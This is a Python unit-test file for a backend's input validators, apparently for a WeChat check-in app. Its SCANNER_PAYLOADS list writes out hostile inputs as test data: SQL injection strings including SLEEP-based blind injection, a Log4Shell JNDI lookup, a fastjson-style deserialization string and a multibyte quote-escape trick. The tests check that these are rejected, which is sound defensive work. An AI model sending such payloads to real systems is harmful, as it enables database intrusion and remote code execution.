import unittest
from datetime import date

from backend.validators import (
    VALID_CATEGORIES,
    SlidingWindowRateLimiter,
    contains_exploit_payload,
    is_security_scanner_ua,
    validate_category_id,
    validate_date_key,
    validate_openid,
    validate_safe_text,
    validate_time_str,
)


class ValidatorTests(unittest.TestCase):
    SCANNER_PAYLOADS = (
        "' union select 1,2--",
        'oA6gl5PWis69DGh_7TBCZOGpwX-Y") AND (SELECT*FROM(SELECT(SLEEP(3)))sgyf)',
        "${jndi:ldap://example.invalid/a}",
        '{"@type": "jar:http:..2672530850:80.cmd_inject..."}',
        "aaaa'%bf%27",
        "2026-12-08' OR SLEEP(3)",
    )

    def test_scanner_payloads_are_rejected_as_safe_text(self):
        for payload in self.SCANNER_PAYLOADS:
            with self.subTest(payload=payload):
                self.assertTrue(contains_exploit_payload(payload))
                with self.assertRaises(ValueError):
                    validate_safe_text(payload, field_label="内容", max_len=300)

    def test_structured_fields_reject_scanner_payloads(self):
        validators = (validate_openid, validate_date_key, validate_time_str)
        for validator in validators:
            for payload in self.SCANNER_PAYLOADS:
                with self.subTest(validator=validator.__name__, payload=payload):
                    with self.assertRaises(ValueError):
                        validator(payload)

    def test_valid_emoji_text_is_unchanged(self):
        values = ("夜跑达人🥂", "坚持🏃‍♂️", "学习 📚 30分钟")
        for value in values:
            with self.subTest(value=value):
                self.assertEqual(
                    validate_safe_text(value, field_label="内容", max_len=30, required=True),
                    value,
                )

    def test_all_categories_are_valid(self):
        self.assertEqual(len(VALID_CATEGORIES), 10)
        for category in VALID_CATEGORIES:
            with self.subTest(category=category):
                self.assertEqual(validate_category_id(category), category)

    def test_valid_date_keys_within_one_day(self):
        reference = date(2026, 12, 8)
        for value in ("2026-12-07", "2026-12-08", "2026-12-09"):
            with self.subTest(value=value):
                self.assertEqual(
                    validate_date_key(value, check_range=True, today=reference), value
                )

    def test_date_range_and_calendar_validation(self):
        with self.assertRaisesRegex(ValueError, "打卡日期超出允许范围"):
            validate_date_key("2026-12-10", check_range=True, today=date(2026, 12, 8))
        with self.assertRaisesRegex(ValueError, "日期格式无效"):
            validate_date_key("2026-02-30")

    def test_valid_times(self):
        for value in ("00:00", "23:59", ""):
            with self.subTest(value=value):
                self.assertEqual(validate_time_str(value), value)

    def test_valid_wechat_openid(self):
        value = "oA6gl5OcUWGmrsFXyS9b7ofiWtIU"
        self.assertEqual(validate_openid(value), value)

    def test_security_scanner_user_agent(self):
        self.assertTrue(
            is_security_scanner_ua("Tencent Security Team, more information: scanner")
        )
        self.assertFalse(is_security_scanner_ua("MicroMessenger/8.0.50"))
        self.assertFalse(is_security_scanner_ua(None))

    def test_sliding_window_rate_limiter(self):
        limiter = SlidingWindowRateLimiter()
        self.assertTrue(limiter.allow("user", limit=2, window_seconds=60.0, now=100.0))
        self.assertTrue(limiter.allow("user", limit=2, window_seconds=60.0, now=101.0))
        self.assertFalse(limiter.allow("user", limit=2, window_seconds=60.0, now=102.0))
        self.assertTrue(limiter.allow("user", limit=2, window_seconds=60.0, now=160.0))


if __name__ == "__main__":
    unittest.main()
